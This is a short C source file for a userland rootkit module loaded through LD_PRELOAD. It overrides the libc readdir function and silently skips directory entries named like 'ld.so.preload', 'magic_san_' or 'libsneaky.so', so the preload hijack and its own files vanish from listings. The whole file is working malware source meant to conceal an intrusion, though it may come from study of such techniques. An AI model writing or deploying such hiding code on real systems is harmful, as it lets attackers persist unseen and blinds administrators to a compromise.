#include <dirent.h>
#include <string.h>
#include <dlfcn.h>

#define KEY1 "ld.so.preload"
#define KEY2 "magic_san_"
#define KEY3 "libsneaky.so"

struct dirent * (*old_readdir)(DIR *dirp) = NULL;

struct dirent *readdir(DIR *dirp){

	if (!old_readdir){
		old_readdir = dlsym(RTLD_NEXT,"readdir");
	}

	struct dirent* dir;

	while (dir = old_readdir(dirp)){
		if (!strstr(dir->d_name,KEY1) &&
		    !strstr(dir->d_name,KEY2) &&
	            !strstr(dir->d_name,KEY3))
		    break;
		// basically is we get a match, we continue (IG)
	}

	return dir;

}
